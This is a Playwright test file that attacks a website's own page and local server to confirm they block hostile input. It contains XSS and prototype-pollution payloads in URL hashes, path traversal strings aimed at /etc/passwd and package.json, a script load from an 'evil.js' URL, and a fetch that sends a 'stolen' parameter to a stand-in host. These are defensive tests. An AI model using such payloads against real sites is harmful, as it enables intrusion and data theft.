// Tries to break into the page the way an attacker would. Every test must fail to get in.
import { expect, test } from '@playwright/test';

const start = async (page, address = '/') => {
  await page.goto(address);
  await page.waitForFunction(() => document.querySelector('.view[hidden]'));
};

const TRICKS = [
  '#work/<img src=x onerror=window.hacked=1>',
  '#work/"><script>window.hacked=1</script>',
  '#javascript:window.hacked=1',
  '#work/security/../../../etc/passwd',
  '#__proto__/constructor',
  '#work/__proto__',
  `#${'A'.repeat(20_000)}`,
  '#%E0%A4%A',
];

test('strange addresses do nothing', async ({ page }) => {
  const errors = [];
  page.on('pageerror', (error) => errors.push(error.message));
  for (const trick of TRICKS) {
    await start(page, `/${trick}`);
    await page.evaluate((hash) => (location.hash = hash), trick);
    await expect(page.locator('.view:not([hidden]) h1')).toBeVisible();
    expect(await page.evaluate(() => window.hacked), trick.slice(0, 60)).toBeUndefined();
  }
  expect(errors).toEqual([]);
});

test('injected scripts, styles and code do not run', async ({ page }) => {
  await start(page);
  const result = await page.evaluate(async () => {
    const tryTo = async (action) => {
      try {
        await action();
        return 'allowed';
      } catch {
        return 'blocked';
      }
    };
    const inline = await tryTo(() => {
      const script = document.createElement('script');
      script.text = 'window.hacked = 1';
      document.head.append(script);
      if (!window.hacked) throw new Error('did not run');
    });
    const outside = await tryTo(
      () =>
        new Promise((resolve, reject) => {
          const script = document.createElement('script');
          Object.assign(script, { onload: resolve, onerror: reject });
          script.setAttribute('src', 'https://example.com/evil.js');
          document.head.append(script);
        }),
    );
    return {
      inline,
      outside,
      html: await tryTo(() => (document.body.innerHTML = '<b>changed</b>')),
      sendAway: await tryTo(() => fetch('https://example.com/?stolen=1')),
      // after a pause, because the test tool itself is allowed to run code directly
      code: await tryTo(
        () =>
          new Promise((resolve, reject) => {
            setTimeout(() => {
              try {
                resolve(new Function('return 1')()); // eslint-disable-line no-new-func
              } catch (error) {
                reject(error);
              }
            });
          }),
      ),
    };
  });
  expect(result).toEqual({
    inline: 'blocked',
    outside: 'blocked',
    html: 'blocked',
    sendAway: 'blocked',
    code: 'blocked',
  });
});

test('the page keeps nothing about the visitor except two settings', async ({ page, context }) => {
  await start(page);
  await page.getByRole('button', { name: 'Switch to light mode' }).click();
  await page.getByRole('button', { name: 'Pause motion' }).click();
  expect(await page.evaluate(() => Object.keys(localStorage).sort())).toEqual(['mode', 'motion']);
  expect(await context.cookies()).toEqual([]);
});

test('the local server only gives out the site', async ({ request }) => {
  for (const path of ['/../package.json', '/%2e%2e/package.json', '/..%2fpackage.json', '/v-x/../../package.json'])
    expect((await request.get(path)).status(), path).toBe(404);
});
